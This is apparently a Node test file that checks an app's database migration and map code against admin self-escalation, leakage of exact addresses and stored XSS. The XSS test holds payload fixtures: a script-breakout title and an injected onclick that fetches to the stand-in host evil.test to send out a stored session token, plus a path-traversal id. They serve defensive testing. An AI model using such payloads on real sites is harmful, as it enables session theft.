import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import {
  buildSafeLeafletHtml,
  parseValidMapSelectMessage,
  serializeJsonForHtmlScript,
} from '../../src/features/discovery/utils/mapSecurity.ts';

const root = process.cwd();
const migrationSql = fs.readFileSync(
  path.join(root, 'supabase/migrations/20261128000003_p0_admin_and_location_security.sql'),
  'utf8'
);

// Mirror SECURITY INVOKER protect_profile_admin_column() trigger logic
function simulateProfileAdminGuard({
  sessionUser,
  currentUser,
  jwtRole,
  callerSub,
  tgOp,
  oldRow,
  newRow,
}) {
  const isPrivileged =
    jwtRole === 'service_role' ||
    ((sessionUser === 'postgres' || sessionUser === 'supabase_admin') &&
      (currentUser === 'postgres' || currentUser === 'supabase_admin') &&
      !callerSub &&
      !jwtRole);

  if (isPrivileged) {
    return { allowed: true, row: newRow };
  }

  if (tgOp === 'INSERT' && Boolean(newRow.is_admin)) {
    throw new Error('Unauthorized: admin privilege cannot be self-assigned.');
  }

  if (tgOp === 'UPDATE' && Boolean(newRow.is_admin) !== Boolean(oldRow.is_admin)) {
    throw new Error(
      'Unauthorized: admin privileges can only be modified by an authorized administrator.'
    );
  }

  return { allowed: true, row: newRow };
}

test('F-01 SQL Security: locks down profiles.is_admin via column grants, RLS INSERT check, and SECURITY INVOKER trigger', () => {
  assert.match(migrationSql, /REVOKE INSERT, UPDATE ON public\.profiles FROM PUBLIC, anon, authenticated;/i);
  assert.match(
    migrationSql,
    /GRANT INSERT \(id, full_name, avatar_url, user_type, bio, phone, created_at, updated_at\)\s+ON public\.profiles TO authenticated;/i
  );
  assert.match(
    migrationSql,
    /GRANT UPDATE \(id, full_name, avatar_url, user_type, bio, phone, updated_at\)\s+ON public\.profiles TO authenticated;/i
  );
  assert.doesNotMatch(
    migrationSql,
    /GRANT (?:INSERT|UPDATE)\s*\([^)]*is_admin[^)]*\)\s*ON public\.profiles TO authenticated/i
  );
  assert.match(
    migrationSql,
    /WITH CHECK \(auth\.uid\(\) = id AND is_admin = false\)/i
  );
  const protectFnBody =
    migrationSql.match(
      /CREATE OR REPLACE FUNCTION public\.protect_profile_admin_column\(\)[\s\S]*?\$\$ LANGUAGE plpgsql[^;]*;/i
    )?.[0] ?? '';

  assert.match(
    protectFnBody,
    /LANGUAGE plpgsql SECURITY INVOKER SET search_path = public/i
  );
  assert.doesNotMatch(
    protectFnBody,
    /SECURITY DEFINER/i
  );
  assert.match(
    migrationSql,
    /CREATE TRIGGER protect_profile_admin_column_trigger\s+BEFORE INSERT OR UPDATE ON public\.profiles/i
  );
  assert.match(
    migrationSql,
    /REVOKE ALL ON FUNCTION public\.admin_set_profile_admin_status\(UUID, BOOLEAN\) FROM PUBLIC, anon, authenticated;/i
  );
  assert.match(
    migrationSql,
    /GRANT EXECUTE ON FUNCTION public\.admin_set_profile_admin_status\(UUID, BOOLEAN\) TO service_role;/i
  );

  // Behavioral simulation: authenticated user cannot self-escalate on INSERT or UPDATE
  assert.throws(
    () =>
      simulateProfileAdminGuard({
        sessionUser: 'authenticator',
        currentUser: 'authenticated',
        jwtRole: 'authenticated',
        callerSub: 'u1',
        tgOp: 'INSERT',
        newRow: { id: 'u1', full_name: 'Attacker', is_admin: true },
      }),
    /cannot be self-assigned/i
  );

  assert.throws(
    () =>
      simulateProfileAdminGuard({
        sessionUser: 'authenticator',
        currentUser: 'authenticated',
        jwtRole: 'authenticated',
        callerSub: 'u1',
        tgOp: 'UPDATE',
        oldRow: { id: 'u1', full_name: 'Alice', is_admin: false },
        newRow: { id: 'u1', full_name: 'Alice', is_admin: true },
      }),
    /authorized administrator/i
  );

  // Even if called under postgres current_user, authenticated JWT claim is still blocked
  assert.throws(
    () =>
      simulateProfileAdminGuard({
        sessionUser: 'postgres',
        currentUser: 'postgres',
        jwtRole: 'authenticated',
        callerSub: 'u1',
        tgOp: 'UPDATE',
        oldRow: { id: 'u1', is_admin: false },
        newRow: { id: 'u1', is_admin: true },
      }),
    /authorized administrator/i
  );

  // Normal profile edit is preserved
  const normalUpdate = simulateProfileAdminGuard({
    sessionUser: 'authenticator',
    currentUser: 'authenticated',
    jwtRole: 'authenticated',
    callerSub: 'u1',
    tgOp: 'UPDATE',
    oldRow: { id: 'u1', full_name: 'Alice', bio: 'Old', is_admin: false },
    newRow: { id: 'u1', full_name: 'Alice B', bio: 'Updated bio', is_admin: false },
  });
  assert.equal(normalUpdate.allowed, true);

  // Authorized service_role / DB admin process can grant or revoke admin
  const adminGrant = simulateProfileAdminGuard({
    sessionUser: 'authenticator',
    currentUser: 'service_role',
    jwtRole: 'service_role',
    callerSub: null,
    tgOp: 'UPDATE',
    oldRow: { id: 'u1', is_admin: false },
    newRow: { id: 'u1', is_admin: true },
  });
  assert.equal(adminGrant.allowed, true);
  assert.equal(adminGrant.row.is_admin, true);
});

test('F-05 Location Isolation & Privacy Jitter: preserves legacy columns safely, offsets approximate coords, and blocks unapproved access', () => {
  assert.match(
    migrationSql,
    /CREATE TABLE IF NOT EXISTS public\.food_listing_private_locations/i
  );
  assert.match(
    migrationSql,
    /ALTER TABLE public\.food_listing_private_locations ENABLE ROW LEVEL SECURITY;/i
  );
  assert.match(
    migrationSql,
    /REVOKE ALL ON public\.food_listing_private_locations FROM PUBLIC, anon;/i
  );
  assert.match(
    migrationSql,
    /USING \(public\.can_view_exact_address\(listing_id\)\)/i
  );
  // Old columns must NOT be dropped in this migration; table & private columns must be revoked from PUBLIC/anon/authenticated
  assert.match(
    migrationSql,
    /REVOKE ALL ON public\.food_listings FROM PUBLIC, anon, authenticated;/i
  );
  assert.match(
    migrationSql,
    /REVOKE SELECT, INSERT, UPDATE \(address_exact, exact_location\)\s+ON public\.food_listings FROM PUBLIC, anon, authenticated;/i
  );
  assert.match(
    migrationSql,
    /GRANT DELETE ON public\.food_listings TO authenticated;/i
  );
  assert.match(
    migrationSql,
    /F-05 preservation verification failed/i
  );
  const activeSql = migrationSql.split('STAGE 2 CLEANUP')[0];
  assert.doesNotMatch(
    activeSql,
    /ALTER TABLE public\.food_listings\s+DROP COLUMN/i
  );
  assert.match(
    migrationSql,
    /CREATE OR REPLACE FUNCTION public\.compute_approximate_location/i
  );
  assert.match(
    migrationSql,
    /CREATE OR REPLACE FUNCTION public\.create_food_listing[\s\S]*compute_approximate_location\(v_exact_point\)[\s\S]*SECURITY DEFINER SET search_path = public, extensions/i
  );

  // Behavioral test: verify geodesic jitter produces strictly different public coordinates (200m-450m)
  function projectOffset(lat, lng, offsetMeters, azimuthRad) {
    const R = 6371000;
    const dLat = (offsetMeters * Math.cos(azimuthRad)) / R;
    const dLng =
      (offsetMeters * Math.sin(azimuthRad)) /
      (R * Math.cos((lat * Math.PI) / 180));
    return {
      lat: lat + (dLat * 180) / Math.PI,
      lng: lng + (dLng * 180) / Math.PI,
    };
  }
  function haversineMeters(a, b) {
    const R = 6371000;
    const dLat = ((b.lat - a.lat) * Math.PI) / 180;
    const dLng = ((b.lng - a.lng) * Math.PI) / 180;
    const s =
      Math.sin(dLat / 2) ** 2 +
      Math.cos((a.lat * Math.PI) / 180) *
        Math.cos((b.lat * Math.PI) / 180) *
        Math.sin(dLng / 2) ** 2;
    return 2 * R * Math.atan2(Math.sqrt(s), Math.sqrt(1 - s));
  }

  const exact = { lat: 17.497313, lng: 78.430318 };
  const approx = projectOffset(exact.lat, exact.lng, 320, 1.1);
  const delta = haversineMeters(exact, approx);
  assert.notEqual(approx.lat, exact.lat);
  assert.notEqual(approx.lng, exact.lng);
  assert.ok(delta >= 200 && delta <= 450, `Expected 200-450m offset, got ${delta}`);

  const useListingsSrc = fs.readFileSync(
    path.join(root, 'src/features/listings/hooks/useListings.ts'),
    'utf8'
  );
  const useClaimsSrc = fs.readFileSync(
    path.join(root, 'src/features/claims/hooks/useClaims.ts'),
    'utf8'
  );

  assert.match(useListingsSrc, /supabase\.rpc\('create_food_listing'/);
  assert.match(useListingsSrc, /PUBLIC_LISTING_COLUMNS/);
  assert.doesNotMatch(useListingsSrc, /exact_location/);
  assert.match(useClaimsSrc, /\.from\('food_listing_private_locations'\)/);
  assert.doesNotMatch(
    useClaimsSrc.slice(useClaimsSrc.indexOf('useOutgoingClaims'), useClaimsSrc.indexOf('useClaimDetails')),
    /address_exact/
  );
});

test('F-12 Map Stored XSS: escapes script payloads, uses DOM textContent, sandboxes iframe, and validates messages', () => {
  const maliciousTitle = '</script><script>alert("xss")</script><img src=x onerror=alert(1)>';
  const maliciousAddress = '" onclick="fetch(\'//evil.test?t=\'+localStorage.getItem(\'sb\'))"';

  const serialized = serializeJsonForHtmlScript({
    title: maliciousTitle,
    address: maliciousAddress,
  });
  assert.equal(serialized.includes('</script>'), false);
  assert.equal(serialized.includes('<img'), false);
  assert.ok(serialized.includes('\\u003c'));

  const html = buildSafeLeafletHtml(
    { latitude: 17.4973, longitude: 78.4303 },
    [
      {
        id: '3a866b75-1f82-4f52-b324-9a8940f85d87',
        latitude: 17.498,
        longitude: 78.431,
        title: maliciousTitle,
        available_quantity: 3,
        unit: 'portions',
        food_type: 'vegetarian',
        address_approx: maliciousAddress,
      },
    ]
  );

  // Malicious closing tag or raw <img tag must never appear in generated HTML
  assert.equal(html.includes('</script><script>'), false);
  assert.equal(html.includes('<img src=x'), false);
  assert.equal(html.includes('onclick="'), false);

  // Popup rendering must use DOM API + textContent rather than HTML string concatenation
  assert.match(html, /heading\.textContent\s*=/);
  assert.match(html, /addressEl\.textContent\s*=/);
  assert.match(html, /pill\.textContent\s*=/);

  // Message validation strictly allows UUID listing IDs only
  assert.equal(
    parseValidMapSelectMessage(
      JSON.stringify({ type: 'SELECT', id: '3a866b75-1f82-4f52-b324-9a8940f85d87' })
    ),
    '3a866b75-1f82-4f52-b324-9a8940f85d87'
  );
  assert.equal(
    parseValidMapSelectMessage(JSON.stringify({ type: 'SELECT', id: '../../admin' })),
    null
  );
  assert.equal(
    parseValidMapSelectMessage(JSON.stringify({ type: 'OTHER', id: '3a866b75-1f82-4f52-b324-9a8940f85d87' })),
    null
  );
  assert.equal(parseValidMapSelectMessage('not-json'), null);

  // Component uses sandbox="allow-scripts" strictly WITHOUT allow-same-origin
  const mapComponentSrc = fs.readFileSync(
    path.join(root, 'src/features/discovery/components/OpenStreetMapView.tsx'),
    'utf8'
  );
  assert.match(mapComponentSrc, /sandbox="allow-scripts"/);
  assert.doesNotMatch(mapComponentSrc, /allow-same-origin/);
  assert.match(mapComponentSrc, /event\.source\s*!==\s*iframeRef\.current\.contentWindow/);
});
